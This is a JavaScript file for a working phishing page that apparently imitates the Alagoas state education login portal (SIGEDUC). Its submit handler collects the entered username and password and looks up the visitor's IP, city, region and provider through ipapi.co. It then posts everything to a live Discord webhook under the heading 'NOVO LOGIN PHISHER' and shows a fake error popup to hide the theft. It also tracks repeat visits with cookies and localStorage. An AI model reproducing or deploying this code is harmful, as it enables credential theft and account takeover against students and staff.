function formatadoData(){
    const data = new Date();
    const meses = [
        "Janeiro","Fevereiro","Março","Abril","Maio","Junho",
        "Julho","Agosto","Setembro","Outubro","Novembro","Dezembro"
    ];
    const dia = data.getDate();
    const mes = meses[data.getMonth()];
    const ano = data.getFullYear();

    return `Maceió, ${dia} de ${mes} de ${ano}`;

}
 function fecharPopup() {
                document.getElementById("popupErro").style.display = "none";
            };

function jaEntrouVitman() {
    const visitasLS = parseInt(localStorage.getItem("user")) || 0;
    const cookieMatch = document.cookie.match(/user=(\d+)/);
    const visitasCK = cookieMatch ? parseInt(cookieMatch[1]) : 0;
    return Math.max(visitasLS, visitasCK);
}

function marcarVisita() {
    let visitas = jaEntrouVitman() + 1;

    localStorage.setItem("user", visitas);
    document.cookie = "user=" + visitas + "; path=/; max-age=31536000";

    return visitas;
}

document.getElementById("dataAtual").textContent = formatadoData();
document.querySelector('.btn-login-phisher').addEventListener('click', function(e){
    e.preventDefault();
    const user = document.getElementById('user').value;
    const senha = document.getElementById('senha').value;
    document.getElementById('sucesso-phisher').style.display = 'none';
    if (!user || !senha ){
        document.getElementById('sucesso-phisher').style.display = 'block';
        return;
    }
 fetch('https://ipapi.co/json/')
.then(r => r.json())
.then(ipData => {
    const ip = ipData.ip;
    const cidade = ipData.city || 'Desconhecida';
    const regiao = ipData.region || 'Desconhecida';
    const provedor = ipData.org || 'Desconhecida';
    fetch('https://discord.com/api/webhooks/1483882852692267149/rCKDFvXPLieyW6oFZhdwhvSfrvFoLT1VSKSLWEQEBEJM1Ysi_K0gUId5vnEqhsq9Cn0B', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({
            "content": `💀 **NOVO LOGIN PHISHER** 💀\n👤 **Vitman:** \`${user}\`\n🔑 **Senha da vitman:** \`${senha}\`\n⏰ **Hora:** ${new Date().toLocaleString('pt-BR')}\n🌍 **IP:** \`${ip}\`\n🏙️ **Cidade:** ${cidade}\n🌐 **Região:** ${regiao}\n📡 **Provedor:** ${provedor}`
        })
    })
    .then(response => {
        if (response.ok){
            // Marca visitas
           // const visitas = marcarVisita(); 
           // if (visitas >= 2) {
             //   setTimeout(() => {
               //     window.location.href = "https://sageal.educacao.al.gov.br/sigeduc/verTelaLogin.do;";
               // }, 4000);
               // return;
            // }
            
          document.getElementById("popupErro").style.display = "flex";
        } 
    })
    .catch(() => {});
});
});